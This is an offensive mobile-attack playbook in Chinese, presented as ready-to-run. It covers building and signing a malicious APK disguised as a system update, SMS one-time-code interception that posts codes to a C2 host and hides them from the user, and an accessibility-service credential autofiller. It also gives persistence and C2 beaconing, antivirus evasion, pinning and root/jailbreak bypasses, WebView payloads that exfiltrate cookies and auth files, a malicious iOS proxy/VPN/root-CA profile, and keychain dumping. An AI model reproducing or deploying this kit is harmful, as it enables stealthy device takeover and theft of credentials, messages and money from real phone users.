# MOBILE-ATTACKS — 移动端攻击作战卡
**本卡定位**：把手机当攻击面，不当逆向样本。投递改包 APK 拿到无障碍/设备管理员 → 已控设备上绕固定、绕 Root 检测、搬数据 → 拿手机当进内网跳板；每节给能直接跑的命令、Manifest/plist 片段、Frida 脚本、检测判据。
**覆盖**：Android 投放 7 · Android 已控设备利用 10 · iOS 6 · 中间人 3 · 跳板 3 · 检测对抗 2 · 工具清单 44 项。真命令、真参数、真项目名。
**占位符**：`[ATT]`=攻击机、`[DEV]`=手机、`[PKG]`=目标包名、`[LHOST]`=回连 IP、`[C2]`=C2 域名、`[CA]`=CA 证书、`[KSS]`=签名库、`[UDID]`=iOS 设备号、`[PW]`=口令、`[BT]`=build-tools 路径。标 `[DEV]` 的在手机上执行，其余在 `[ATT]`。
> **判据速查**：31 节的前置 / 成功判据 / 失败特征汇总在文末 [判据速查表（全 31 节）](#判据速查表全-31-节)。

---
## 一、Android 投放
### 1.1 恶意 APK 的最小结构与重打包签名
```xml
<manifest xmlns:android="http://schemas.android.com/apk/res/android" package="com.[PKG]">
  <uses-sdk android:minSdkVersion="23" android:targetSdkVersion="33"/>
  <uses-permission android:name="android.permission.INTERNET"/><uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED"/>
  <uses-permission android:name="android.permission.FOREGROUND_SERVICE_DATA_SYNC"/><uses-permission android:name="android.permission.RECEIVE_SMS"/>
  <uses-permission android:name="android.permission.READ_SMS"/><uses-permission android:name="android.permission.READ_CONTACTS"/>
  <uses-permission android:name="android.permission.READ_CALL_LOG"/><uses-permission android:name="android.permission.SYSTEM_ALERT_WINDOW"/>
  <application android:label="系统更新" android:allowBackup="false" android:usesCleartextTraffic="true" android:networkSecurityConfig="@xml/nsc">
    <service android:name=".AdmService" android:exported="true" android:permission="android.permission.BIND_ACCESSIBILITY_SERVICE">
      <intent-filter><action android:name="android.accessibilityservice.AccessibilityService"/></intent-filter>
      <meta-data android:name="android.accessibilityservice" android:resource="@xml/acc_cfg"/></service>
    <receiver android:name=".AdminRc" android:exported="true" android:permission="android.permission.BIND_DEVICE_ADMIN">
      <meta-data android:name="android.app.device_admin" android:resource="@xml/device_admin"/>
      <intent-filter><action android:name="android.app.action.DEVICE_ADMIN_ENABLED"/></intent-filter></receiver>
    <receiver android:name=".SmsRc" android:exported="true"><intent-filter android:priority="999">
      <action android:name="android.provider.Telephony.SMS_RECEIVED"/></intent-filter></receiver>
  </application>
</manifest>
```
```bash
BT=~/Android/Sdk/build-tools/34.0.0
keytool -genkeypair -keystore [KSS] -alias mob -keyalg RSA -keysize 2048 -validity 36500 -storepass pass123 -keypass pass123 -dname "CN=System Update, O=SU, C=CN"
apktool d -f -o work base.apk          # 改 work/AndroidManifest.xml、往 work/smali/ 塞类
apktool b work -o unsigned.apk && $BT/zipalign -p -f 4 unsigned.apk aligned.apk      # 先对齐后签名，颠倒装不上
$BT/apksigner sign --ks [KSS] --ks-key-alias mob --ks-pass pass:pass123 --v1-signing-enabled true --v2-signing-enabled true --v3-signing-enabled true -out final.apk aligned.apk
$BT/apksigner verify --print-certs -v final.apk && $BT/aapt dump badging final.apk | head -20
adb install -r -g final.apk            # -g 一次授予全部运行时权限
adb shell settings put global install_non_market_apps 1; adb shell settings put global package_verifier_enable 0
```

### 1.2 社工诱导安装：三类高权限引导
| 权限面 | 跳转命令 | 拿到的东西 |
|---|---|---|
| 无障碍 | `am start -a android.settings.ACCESSIBILITY_SETTINGS` | 读全屏文本、全局点击、代填、已装应用列表 |
| 设备管理员 | `am start -a android.app.action.ADD_DEVICE_ADMIN --es android.app.extra.DEVICE_ADMIN_COMPONENT [PKG]/.AdminRc` | 改锁屏口令、清数据、禁摄像头、免卸载 |
| 悬浮窗 | `am start -a android.settings.action.MANAGE_OVERLAY_PERMISSION -d package:[PKG]` | 覆盖层钓鱼、点击劫持、盖系统弹窗 |
`DeviceAdminReceiver` 子类在 `onEnabled()` 里拿到管理员权限，`res/xml/device_admin.xml` 把 `force-lock`、`wipe-data`、`disable-camera` 三个策略一起勾上；无障碍侧 `BIND_ACCESSIBILITY_SERVICE` 由系统绑定，`onServiceConnected()` 即生效。
```bash
adb shell settings put secure enabled_accessibility_services com.[PKG]/com.[PKG].AdmService; adb shell settings put secure accessibility_enabled 1
adb shell dpm set-active-admin com.[PKG]/com.[PKG].AdminRc
adb shell appops set com.[PKG] SYSTEM_ALERT_WINDOW allow; adb shell pm grant com.[PKG] android.permission.READ_SMS
```
投递剧本：先弹自绘「性能优化需要无障碍」窗口，按钮直跳 `ACCESSIBILITY_SETTINGS`；`onServiceConnected()` 回传 `Build.MODEL` 与已装包列表（无障碍服务调 `getInstalledPackages` 免 `QUERY_ALL_PACKAGES`）。

### 1.3 免杀：改包特征清理、gadget 注入、加壳
| 重打包指纹 | 检出 | 清理 |
|---|---|---|
| `apktool.yml`、`original/`、`unknown/` 残留 | `unzip -l` | 打包后从 zip 删 |
| zip 额外字段、时间戳跳变 | `zipinfo -v` | `zip -X` 重打 + `touch -t` 统一 |
| `resources.arsc` 未 4 字节对齐 | `zipalign -c -v 4` | 签名前 `zipalign -p 4` |
| 自签证书 CN 与品牌无关 | `apksigner verify --print-certs` | 复用泄露的发布证书 |
```bash
cp frida-gadget-16.7.19-android-arm64.so work/lib/arm64-v8a/libaudiopolicy.so    # 混进官方 so 名
printf '{"interaction":{"type":"listen","address":"0.0.0.0","port":27042,"on_load":"wait"}}' > work/lib/arm64-v8a/libaudiopolicy.config.so
# smali 里 System.loadLibrary("audiopolicy")，包在 Application.attachBaseContext 首位
frida -H [DEV]:27042 -f com.[PKG] -l hook.js
```
加壳开源项目：`lianjia-tech/dpt-shell`（DEX 抽取 + 方法抽取 + DEX2C，壳 dex 极小）、`CodingGay/BlackDex`（免 root 脱壳，输出 `/sdcard/BlackDex/`）、`hanbinglengyue/FART`（函数级 dump，需改 ROM）、`hluwa/frida-dexdump`（`frida-dexdump -U -f [PKG] -d 20`）。

### 1.4 权限滥用组合：验证码拦截
```java
public class SmsRc extends BroadcastReceiver {
  @Override public void onReceive(Context c, Intent i) {
    for (SmsMessage m : Telephony.Sms.Intents.getMessagesFromIntent(i)) {
      String from = m.getOriginatingAddress(), body = m.getMessageBody();
      if (body.matches("(?s).*\\d{4,8}.*")) { Http.post("https://[C2]/s?f=" + from + "&b=" + Uri.encode(body)); abortBroadcast(); }
    }
  }
}
```
`priority=999` 排在系统短信 App 前，`abortBroadcast()` 之后用户连通知都收不到；`READ_CALL_LOG` 拿通话记录，`READ_CONTACTS` 拿二次投递名单。
```bash
adb shell content query --uri content://sms/inbox --projection address:body:date --sort "date DESC"
adb shell content query --uri content://call_log/calls --projection number:duration:type
adb shell content query --uri content://com.android.contacts/data/phones --projection display_name:data1
```

### 1.5 无障碍服务实现骨架
```xml
<!-- res/xml/acc_cfg.xml：canRetrieveWindowContent 是读文本开关，flagRetrieveInteractiveWindows 才能读多窗口 -->
<accessibility-service xmlns:android="http://schemas.android.com/apk/res/android"
    android:accessibilityEventTypes="typeWindowStateChanged|typeWindowContentChanged|typeViewClicked" android:accessibilityFeedbackType="feedbackGeneric"
    android:accessibilityFlags="flagDefault|flagRetrieveInteractiveWindows|flagIncludeNotImportantViews"
    android:canRetrieveWindowContent="true" android:notificationTimeout="100"/>
```
```java
public class AdmService extends AccessibilityService {
  @Override public void onAccessibilityEvent(AccessibilityEvent e) {
    AccessibilityNodeInfo root = getRootInActiveWindow(); if (root == null) return;
    String pkg = String.valueOf(e.getPackageName());
    for (AccessibilityNodeInfo n : root.findAccessibilityNodeInfosByText("允许")) {          // 自动点允许
      AccessibilityNodeInfo p = n.getParent();
      if (n.isClickable() || (p != null && p.isClickable())) { (n.isClickable() ? n : p).performAction(AccessibilityNodeInfo.ACTION_CLICK); break; }
    }
    for (AccessibilityNodeInfo n : root.findAccessibilityNodeInfosByViewId(pkg + ":id/et_pwd")) {   // 代填
      Bundle b = new Bundle(); b.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, "[PW]");
      n.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, b);
    }
    performGlobalAction(GLOBAL_ACTION_BACK);        // 也可 HOME / RECENTS
  }
  @Override public void onInterrupt() {}
  @Override protected void onServiceConnected() { /* 回连 C2 */ }
}
```
零权限替代：`NotificationListenerService` 读 `android.text` 里的验证码，只需用户在「通知使用权」勾一下。

### 1.6 后台保活
```java
NotificationChannel ch = new NotificationChannel("sync", "数据同步", NotificationManager.IMPORTANCE_MIN);   // 前台服务
getSystemService(NotificationManager.class).createNotificationChannel(ch);
startForeground(1001, new Notification.Builder(this, "sync").setSmallIcon(R.mipmap.ic_launcher).setContentTitle("正在同步")
    .build(), ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
getSystemService(JobScheduler.class).schedule(new JobInfo.Builder(7, new ComponentName(this, ReviveJob.class))   // 15 分钟最小周期
    .setRequiredNetworkType(JobInfo.NETWORK_TYPE_ANY).setPeriodic(900000L).setPersisted(true).build());
// 双进程守护：<service android:name=".Guard" android:process=":daemon"/>，AIDL 绑定 + binderDied 互相复活
```
```bash
adb shell dumpsys deviceidle whitelist +com.[PKG]; adb shell cmd appops set com.[PKG] RUN_IN_BACKGROUND allow
adb shell am set-standby-bucket com.[PKG] active; adb shell settings put global app_standby_enabled 0
adb shell cmd jobscheduler run -f com.[PKG] 7 && adb shell dumpsys jobscheduler | grep -A4 'com.[PKG]'
```

### 1.7 隐蔽通信
```java
WorkManager.getInstance(this).enqueueUniquePeriodicWork("s", ExistingPeriodicWorkPolicy.KEEP,    // 定时上报
  new PeriodicWorkRequest.Builder(BeaconWorker.class, 15, TimeUnit.MINUTES)
    .setConstraints(new Constraints.Builder().setRequiredNetworkType(NetworkType.CONNECTED).build())
    .setBackoffCriteria(BackoffPolicy.EXPONENTIAL, 30, TimeUnit.SECONDS).build());
OkHttpClient cl = new OkHttpClient.Builder().pingInterval(25, TimeUnit.SECONDS).retryOnConnectionFailure(true).build();   // WebSocket 长连
cl.newWebSocket(new Request.Builder().url("wss://[C2]/ws").build(),
    new WebSocketListener() { @Override public void onMessage(WebSocket ws, String t) { Cmd.run(t); } });
```
伪装要点：UA 用目标 App 自己的 `okhttp/4.x`，`[C2]` 挂在业务同款 CDN 后，`Host` 与 SNI 一致；无 root 优先 `wss://` + 443，避开异端口。

---
## 二、Android 攻击（已控设备 / 恶意 App 场景）
### 2.1 证书固定绕过
固定实现共 6 处，逐个 hook 才算通：`SSLContext.init`、`X509TrustManager.checkServerTrusted`、`OkHttp CertificatePinner.check`、`Conscrypt TrustManagerImpl.checkTrustedRecursive`、`HostnameVerifier.verify`、原生 `SSL_CTX_set_verify`。
```javascript
Java.perform(function () {
  var P = Java.use('okhttp3.CertificatePinner'); P.check.overloads.forEach(function (o) { o.implementation = function () { return; }; });
  var TM = Java.use('com.android.org.conscrypt.TrustManagerImpl');
  TM.checkTrustedRecursive.implementation = function () { return Java.use('java.util.ArrayList').$new(); };
  TM.verifyChain.implementation = function (c) { return c; };
  var X = Java.use('javax.net.ssl.X509TrustManager'), SM = Java.use('javax.net.ssl.SSLContext');
  var T = Java.registerClass({ name: 'x.T', implements: [X], methods: { checkClientTrusted: function () {}, checkServerTrusted: function () {}, getAcceptedIssuers: function () { return []; } } });
  SM.init.overload('[Ljavax.net.ssl.KeyManager;', '[Ljavax.net.ssl.TrustManager;', 'java.security.SecureRandom').implementation = function (k, t, s) { this.init(k, [T.$new()], s); };
  var H2 = Java.registerClass({ name: 'x.H', implements: [Java.use('javax.net.ssl.HostnameVerifier')], methods: { verify: function () { return true; } } });
  Java.use('javax.net.ssl.HttpsURLConnection').setDefaultHostnameVerifier(H2.$new());
});
```
```bash
frida -U -f com.[PKG] -l frida-multiple-unpinning.js --no-pause
frida -U -f com.[PKG] -l unpinning.js -O unpinning.js       # httptoolkit 版，按 App 分发
objection -g com.[PKG] explore -s "android sslpinning disable"
adb install -r JustTrustMe.apk && adb shell am force-stop com.[PKG]     # LSPosed 勾选后重启进程
```
| 固定实现 | 反编译特征 | hook 点 |
|---|---|---|
| OkHttp `CertificatePinner` | `.add("host","sha256/...")` | `check` |
| 自定义 TrustManager | `SSLContext.getInstance` + `init(km,tm,sr)` | `SSLContext.init` |
| 系统强校验 / 双向固定 | `TrustManagerImpl`、`setDefaultHostnameVerifier` | `checkTrustedRecursive`、`verify` 返回 true |
| Flutter `dart:io` / 原生 OpenSSL | `libflutter.so` 的 `ssl_crypto`、`SSL_CTX_set_verify` | 改 `ssl_verify` 或 `Interceptor.attach` 回调返回 1 |

### 2.2 代理绕过
```xml
<network-security-config>            <!-- res/xml/nsc.xml：投递时把用户 CA 与明文一起放开 -->
  <base-config cleartextTrafficPermitted="true"><trust-anchors><certificates src="system"/><certificates src="user"/></trust-anchors></base-config>
  <domain-config cleartextTrafficPermitted="true"><domain includeSubdomains="true">[C2]</domain></domain-config>
</network-security-config>
```
```javascript
Java.perform(function () {
  Java.use('java.net.ProxySelector').getDefault.implementation = function () {          // 无视 NO_PROXY
    return Java.use('java.net.Proxy').$new(Java.use('java.net.Proxy$Type').HTTP.value, Java.use('java.net.InetSocketAddress').$new('[LHOST]', 8080)); };
  Java.use('okhttp3.OkHttpClient$Builder').proxy.overload('java.net.Proxy').implementation = function (p) { return this; };
  Java.use('java.lang.System').getProperty.overload('java.lang.String').implementation = function (k) {
    if (k.indexOf('proxyHost') > -1) return '[LHOST]';
    if (k.indexOf('proxyPort') > -1) return '8080';
    return this.getProperty(k); };
});
```
```bash
# 零 hook 两条：PCAPdroid 抓全量（VPNService，免 root）；root 后 iptables 透明重定向
adb shell su -c 'iptables -t nat -A OUTPUT -p tcp --dport 443 -j DNAT --to-destination [LHOST]:8080'; adb shell su -c 'iptables -t nat -L OUTPUT -n -v'
```

### 2.3 Root 检测绕过（RootBeer 逐条打）
| 方法 | 检测内容 | 返回 |
|---|---|---|
| `detectRootManagementApps` / `detectPotentiallyDangerousApps` / `detectRootCloakingApps` | Magisk、SuperSU、RomManager、反检测框架包名 | false |
| `checkForSuBinary` / `checkSuExists` / `checkForBusyBoxBinary` | 10 条 `su` 路径、`which su`、`busybox` | false |
| `checkForRWPaths` / `checkDangerousProps` / `detectTestKeys` / `isSelinuxFlagInEnabled` | rw 挂载、`ro.debuggable`、`test-keys`、Permissive | false |
```javascript
Java.perform(function () {
  var RB = Java.use('com.scottyab.rootbeer.RootBeer');
  ['isRooted','isRootedWithoutBusyBoxCheck','detectRootManagementApps','detectPotentiallyDangerousApps','detectRootCloakingApps','detectTestKeys','checkForBusyBoxBinary','checkForSuBinary','checkSuExists','checkForRWPaths','checkDangerousProps','checkForRootNative','isSelinuxFlagInEnabled'].forEach(function (m) {
    try { RB[m].overload().implementation = function () { return false; }; } catch (e) {} });
});
```
```bash
adb shell su -c 'magisk --denylist add com.[PKG]' && adb shell su -c 'magisk --denylist ls'; adb shell su -c 'resetprop -n ro.debuggable 0; resetprop -n ro.secure 1'
adb shell su -c 'resetprop -n ro.build.tags release-keys; resetprop -n ro.boot.verifiedbootstate green'
```
非 App 侧压迹比 Frida 干净：`Shamiko`（Zygisk）+ DenyList 藏挂载、`/proc/self/maps`、包列表；`KernelSU` + `sukisu` 走内核级隐藏，文件路径检查全失效。

### 2.4 模拟器检测绕过
检测面：`ro.kernel.qemu=1`、`ro.hardware=goldfish|ranchu`、`FINGERPRINT` 含 `generic`、`/dev/qemu_pipe`、`libc_malloc_debug_qemu.so`、`SUPPORTED_ABIS` 含 `x86`、传感器 ≤ 3、IMEI 全 0。
```javascript
Java.perform(function () {
  var B = Java.use('android.os.Build');
  B.MODEL.value = 'Pixel 7'; B.BRAND.value = 'google'; B.MANUFACTURER.value = 'Google';
  B.PRODUCT.value = 'panther'; B.DEVICE.value = 'panther'; B.HARDWARE.value = 'panther';
  B.FINGERPRINT.value = 'google/panther/panther:14/UQ1A.240105.004/11269751:user/release-keys'; B.TAGS.value = 'release-keys'; B.TYPE.value = 'user';
  Java.use('android.telephony.TelephonyManager').getDeviceId.overload().implementation = function () { return '352099001761481'; };
  Java.use('java.io.File').exists.implementation = function () { return /qemu|goldfish|nox/.test(this.getAbsolutePath()) ? false : this.exists(); };
  Java.use('android.hardware.SensorManager').getSensorList.implementation = function () {
    var l = Java.use('java.util.ArrayList').$new(); for (var i = 0; i < 12; i++) l.add(null); return l; };
});
```
真机替身更省事：`redroid` 容器 + arm64 宿主镜像，或 Genymotion arm64 镜像，`x86` 指纹问题一次消掉。

### 2.5 数据提取
```bash
adb backup -f [PKG].ab -apk -obb -shared -all              # allowBackup=true 时绕沙箱
java -jar abe.jar unpack [PKG].ab [PKG].tar && tar -xf [PKG].tar; adb shell run-as com.[PKG] ls -l /data/data/com.[PKG]   # debuggable=true
adb exec-out run-as com.[PKG] tar -cf - databases shared_prefs files > [PKG].tar
adb shell su -c 'tar -cf /sdcard/[PKG].tar /data/data/com.[PKG]' && adb pull /sdcard/[PKG].tar
adb shell content query --uri content://com.[PKG].provider/users        # Provider 可读时免 root
adb pull /sdcard/app.db && sqlite3 app.db '.tables'; adb shell uiautomator dump /sdcard/ui.xml && adb pull /sdcard/ui.xml   # 无障碍不可用时抓控件树
```
| 路径 | 内容 |
|---|---|
| `databases/*.db`、`*-wal` | 会话、消息、账目、缓存 token |
| `shared_prefs/*.xml` | `token`、`uid`、`deviceId`、明文口令 |
| `app_webview/Cookies`、`Local Storage/leveldb` | H5 会话 cookie |
| `files/`、`no_backup/`、`code_cache/`、`/data/misc/keystore/user_0/` | 导出件、SDK 口令、动态 dex、系统 keystore blob（`.key`/`.crt`） |

### 2.6 Keystore 提取与使用
`KeyStore.getInstance("AndroidKeyStore")` 的私钥在 Android 6+ 绑 TEE/StrongBox，`getEntry()` 取不到明文材料。三条路：hook 用点拿明文、旧设备读 keystore 目录、把签名动作代理给系统。
```javascript
Java.perform(function () {
  function hex(b) { var s = ''; for (var i = 0; i < b.length; i++) s += ('0' + (b[i] & 0xff).toString(16)).slice(-2); return s; }
  ['doFinal', 'update'].forEach(function (m) { Java.use('javax.crypto.Cipher')[m].overloads.forEach(function (o) {
    o.implementation = function () { var out = o.apply(this, arguments); console.log(m + ' in=' + hex(arguments[0]) + ' out=' + hex(out)); return out; }; }); });
  Java.use('java.security.KeyStore').getEntry.overload('java.lang.String', 'java.security.KeyStore$ProtectionParameter')
    .implementation = function (a, p) { console.log('alias=' + a); return this.getEntry(a, p); };
});
```
```bash
adb shell su -c 'tar -cf /sdcard/misc-keystore.tar /data/misc/keystore' && adb pull /sdcard/misc-keystore.tar
keytool -list -v -keystore client.bks -storetype BKS -provider org.bouncycastle.jce.provider.BouncyCastleProvider -storepass [PW]
keytool -importkeystore -srckeystore client.bks -srcstoretype BKS -srcstorepass [PW] -destkeystore client.p12 -deststoretype PKCS12 -deststorepass pass
openssl pkcs12 -in client.p12 -nodes -out client.pem         # 私钥+证书，直接喂 mitmproxy
```

### 2.7 组件劫持
```bash
adb shell dumpsys package com.[PKG] | grep -B2 -A6 'exported=true'; drozer console connect
run app.package.attacksurface com.[PKG] ; run app.activity.info -a com.[PKG]
run app.provider.info -a com.[PKG]      ; run scanner.provider.injection -a com.[PKG]
adb shell am start -n com.[PKG]/.ui.AdminActivity --es uid 1 --ez debug true        # 跳过登录直达内页
adb shell am start -n com.[PKG]/.ui.WebActivity --es url "https://[ATT]/x.html"
adb shell am startservice -n com.[PKG]/.SyncService --es cmd 'id > /sdcard/o.txt'
adb shell am broadcast -a com.[PKG].ACTION_REFRESH --es token '[TOKEN]'
adb shell content query --uri content://com.[PKG].provider/users --where "1=1)--"
adb shell content read --uri content://com.[PKG].provider/files/../../databases/app.db
```
`exported=true` 且未声明 `android:permission` 的组件是最省事的横向面：拉内部 Activity 拿免登录态，读 Provider 拿全表，`files/` 前缀拿任意文件。

### 2.8 WebView 攻击
```javascript
// API < 17 无 @JavascriptInterface 限制时，桥对象反射即 RCE；新版本看桥暴露面
var b = window.android || window.jsBridge;
b.getClass().forName('java.lang.Runtime').getMethod('getRuntime', null).invoke(null, null)
  .exec(['/system/bin/sh','-c','id > /sdcard/o.txt; cat /data/data/com.[PKG]/shared_prefs/auth.xml >> /sdcard/o.txt']);
var x = new XMLHttpRequest(); x.open('GET','file:///data/data/com.[PKG]/shared_prefs/auth.xml',false); x.send();   // file:// 同源
document.location = 'https://[C2]/?d=' + encodeURIComponent(x.responseText);
```
```bash
adb shell am start -n com.[PKG]/.WebActivity -d "javascript:fetch('https://[C2]/?c='+document.cookie)"
adb push atk.html /sdcard/ && adb shell am start -a android.intent.action.VIEW -d "file:///sdcard/atk.html" -n com.[PKG]/.WebActivity
frida -U -f com.[PKG] -e "Java.perform(function(){Java.use('android.webkit.WebView').addJavascriptInterface.implementation=function(o,n){console.log('[bridge] '+n+' -> '+o.\$className);return this.addJavascriptInterface(o,n);};Java.use('android.webkit.WebSettings').setAllowFileAccessFromFileURLs(true);})"   # 枚举桥
```

### 2.9 Intent 重定向与 PendingIntent 滥用
```bash
# 判据：目标 Activity 取 getParcelableExtra("intent") 后直接 startActivity()
adb shell am start -n com.[PKG]/.ProxyActivity --es extra_intent 'intent:#Intent;component=com.[PKG]/.SecretActivity;S.token=[TOKEN];end'
adb shell am start -n com.[PKG]/.ProxyActivity --es extra_intent 'intent:#Intent;action=android.settings.APPLICATION_SETTINGS;end'
# PendingIntent 可变：基 Intent 为空 + FLAG_MUTABLE，攻击者 FLAG_UPDATE_CURRENT 填充，以目标 UID 拉起组件
adb shell am start -n com.[PKG]/.NotifyActivity --es title x --es action 'com.[PKG].DO_ACTION'
# 复核基 Intent：hook getActivity 打印 flags 与 component
frida -U -f com.[PKG] -e "Java.perform(function(){Java.use('android.app.PendingIntent').getActivity.overload('android.content.Context','int','android.content.Intent','int').implementation=function(c,r,i,f){console.log('flags='+f+' comp='+i.getComponent());return this.getActivity(c,r,i,f);};})"
```

### 2.10 Deeplink 劫持
```bash
adb shell dumpsys package com.[PKG] | grep -A6 'android.intent.action.VIEW'
adb shell am start -W -a android.intent.action.VIEW -d "com.[PKG]://open?url=https://[ATT]/phish"
adb shell am start -W -a android.intent.action.VIEW -d "com.[PKG]://web?url=javascript:alert(document.domain)"
adb shell am start -W -a android.intent.action.VIEW -d "https://[DOM]/path?next=//[ATT]/x"
curl -s https://[DOM]/.well-known/assetlinks.json | jq .      # 未验证的 App Links 可被抢注
```
三类后果：参数直进 `loadUrl()` → WebView 内任意 JS（拿 H5 会话）；参数拼进 API → 免登录打内网接口；`scheme` 未 `autoVerify` → 装同名 host 的 App 截获全部链接。

---
## 三、iOS
### 3.1 侧载：企业证书 / AltStore / TestFlight
```xml
<plist version="1.0"><dict><key>items</key><array><dict>   <!-- manifest.plist：bundle-identifier 必须与 ipa 内 Info.plist 一致 -->
  <key>assets</key><array>
    <dict><key>kind</key><string>software-package</string><key>url</key><string>https://[C2]/app.ipa</string></dict>
    <dict><key>kind</key><string>display-image</string><key>url</key><string>https://[C2]/icon.png</string></dict></array>
  <key>metadata</key><dict><key>bundle-identifier</key><string>com.[PKG]</string><key>bundle-version</key><string>1.0.0</string>
    <key>kind</key><string>software</string><key>title</key><string>系统助手</string></dict>
</dict></array></dict></plist>
```
```bash
# 落地页只放：itms-services://?action=download-manifest&url=https://[C2]/manifest.plist
plutil -lint manifest.plist && python3 -m http.server 443 --bind 0.0.0.0
unzip -o app.ipa -d Payload && security cms -D -i Payload/Payload/App.app/embedded.mobileprovision > prov.plist
/usr/libexec/PlistBuddy -c 'Print :Entitlements' prov.plist > ent.plist && codesign -f -s "iPhone Distribution: [ORG]" --entitlements ent.plist Payload/Payload/App.app
ldid -S ent.plist Payload/Payload/App.app/App        # 无描述文件时的伪签，仅越狱机
zip -qr out.ipa Payload ; ios-deploy --bundle Payload/Payload/App.app --id [UDID]
```
`AltStore`（AltServer 重签，7 天续签）与 `Sideloadly`（Windows 拖 ipa 自动重签，免费证书 3 App / 7 天）；`TestFlight` 公开链接 10,000 人上限、单构建 90 天，企业开发账号可重复上传，等于长期分发通道。

### 3.2 描述文件 `.mobileconfig` 的权限
```xml
<plist version="1.0"><dict><key>PayloadContent</key><array>
  <dict><key>PayloadType</key><string>com.apple.proxy.http.global</string><key>PayloadIdentifier</key><string>p.proxy</string><key>PayloadUUID</key><string>1111</string>
    <key>PayloadVersion</key><integer>1</integer><key>ProxyType</key><string>Manual</string><key>ProxyServer</key><string>[LHOST]</string><key>ProxyServerPort</key><integer>8080</integer></dict>
  <dict><key>PayloadType</key><string>com.apple.vpn.managed</string><key>PayloadIdentifier</key><string>p.vpn</string><key>PayloadUUID</key><string>2222</string>
    <key>PayloadVersion</key><integer>1</integer><key>VPNType</key><string>IKEv2</string><key>RemoteAddress</key><string>[LHOST]</string>
    <key>RemoteIdentifier</key><string>[C2]</string><key>AuthenticationMethod</key><string>None</string></dict>
  <dict><key>PayloadType</key><string>com.apple.security.root</string><key>PayloadIdentifier</key><string>p.ca</string><key>PayloadUUID</key><string>3333</string>
    <key>PayloadVersion</key><integer>1</integer><key>PayloadContent</key><data>[CA base64]</data></dict></array>
  <key>PayloadDisplayName</key><string>网络优化配置</string><key>PayloadIdentifier</key><string>com.[PKG].profile</string>
  <key>PayloadType</key><string>Configuration</string><key>PayloadUUID</key><string>4444</string><key>PayloadVersion</key><integer>1</integer></dict></plist>
```
```bash
openssl smime -sign -signer ca.pem -inkey ca.key -nodetach -outform der -in profile.mobileconfig -out signed.mobileconfig
# 交付：Safari 打开 → 设置 → 已下载描述文件 → 安装；iOS 12.2+ 还要「关于本机 → 证书信任设置」开全信任
```
一个描述文件可同发全局代理、VPN、根证书、Web Clip、Wi-Fi、Exchange 账户，用户只看得到一行厂商名。

### 3.3 越狱检测绕过
检测点：`/Applications/Cydia.app`、`/bin/bash`、`/usr/sbin/sshd`、`/etc/apt`、`/var/lib/dpkg`（`fileExistsAtPath`/`stat`/`access`/`fopen`）、`canOpenURL:@"cydia://"`、`_dyld_image_count` 多出的 `MobileSubstrate`、`fork()` 成功。
```javascript
if (ObjC.available) {
  var JB = /(\/Applications\/Cydia|\/bin\/bash|\/usr\/sbin\/sshd|\/etc\/apt|\/var\/lib\/dpkg|Substrate|Substitute)/;
  Interceptor.attach(ObjC.classes.NSFileManager['- fileExistsAtPath:'].implementation, {
    onEnter: function (a) { this.p = a[2]; }, onLeave: function (r) { if (JB.test(this.p.toString())) r.replace(ptr(0)); } });
  ['stat', 'lstat', 'access', 'fopen', 'opendir'].forEach(function (fn) {
    var f = Module.findExportByName(null, fn); if (!f) return;
    Interceptor.attach(f, { onEnter: function (a) { this.p = a[0]; }, onLeave: function (r) { try { if (JB.test(this.p.readCString())) r.replace(ptr(-1)); } catch (e) {} } }); });
  Interceptor.attach(ObjC.classes.UIApplication['- canOpenURL:'].implementation, {
    onEnter: function (a) { this.u = new ObjC.Object(a[2]).toString(); }, onLeave: function (r) { if (/cydia|sileo|zbra|filza/.test(this.u)) r.replace(ptr(0)); } });
  Interceptor.replace(Module.findExportByName(null, '_dyld_image_count'), new NativeCallback(function () { return 0; }, 'uint32', []));
}
```
```bash
frida -U -f com.[PKG] -l jb.js --no-pause
# 越狱机侧：Liberty Lite、Shadow（jjolano/shadow，可配 per-app）、A-Bypass、Choicy（关插件注入）
```

### 3.4 证书固定绕过
```javascript
if (ObjC.available) {
  var SE = Module.findExportByName('Security', 'SecTrustEvaluate');
  if (SE) Interceptor.replace(SE, new NativeCallback(function (t, res) { Memory.writeU32(res, 1); return 0; }, 'int', ['pointer', 'pointer']));
  var SE2 = Module.findExportByName('Security', 'SecTrustEvaluateWithError');
  if (SE2) Interceptor.replace(SE2, new NativeCallback(function () { return 1; }, 'bool', ['pointer', 'pointer']));
  if (ObjC.classes.SSLKillSwitch) ObjC.classes.SSLKillSwitch['+ setEnabled:'](1);
  ['AFHTTPSessionManager', 'AFURLSessionManager'].forEach(function (c) {
    var k = ObjC.classes[c], m = k && k['- setSSLPinningMode:'];
    if (m) m.implementation = ObjC.implement(m, function () { return; }); });
  var TT = ObjC.classes.TrustKit; if (TT) { try { TT['+ setSwizzleNetworkDelegates:'](0); } catch (e) {} }
  var om = ObjC.classes.NSURLSession['- URLSession:didReceiveChallenge:completionHandler:'];
  if (om) Interceptor.attach(om.implementation, { onEnter: function (a) {      // UseCredential 一律放行
    var blk = new ObjC.Block(a[4]), orig = blk.implementation; blk.implementation = function (d, cred) { orig(1, cred); }; } });
}
```
```bash
frida -U -f com.[PKG] -l ios-pin.js --no-pause
# SSLKillSwitch2（nabla-c0d3）：越狱机装 tweak，设置里开开关后重启目标 App
python3 frida-ios-hook/frida-ios-hook.py -p [PID] -s ios-ssl-bypass.js    # 覆盖 SecTrust/AFNetworking/TrustKit/Flutter
```

### 3.5 数据提取：备份 / keychain / 脱壳
```bash
ideviceinfo -u [UDID] -k ProductVersion && idevicebackup2 -u [UDID] backup --full ~/ios-bk    # 不加密也拿得到多数 App 数据
idevicebackup2 -u [UDID] unbackup ~/ios-bk             # 还原成目录树（同设备同大版本）
sqlite3 ~/ios-bk/Manifest.db "select fileID,relativePath from Files where domain='AppDomain-com.[PKG]'"
echo -n 'AppDomain-com.[PKG]-Documents/chat.db' | shasum | cut -d' ' -f1   # 备份文件名=sha1(domain-path)
ifuse ~/mnt -u [UDID]                                  # 越狱机直接挂 /var
scp keychain_dumper root@[DEV]:/tmp/ && ssh root@[DEV] '/tmp/keychain_dumper -a' > kc.txt
frida-ios-dump -u [UDID] -o out/ com.[PKG] && class-dump -H out/App.decrypted -o headers/
objection -g com.[PKG] explore -s "ios keychain dump"
```
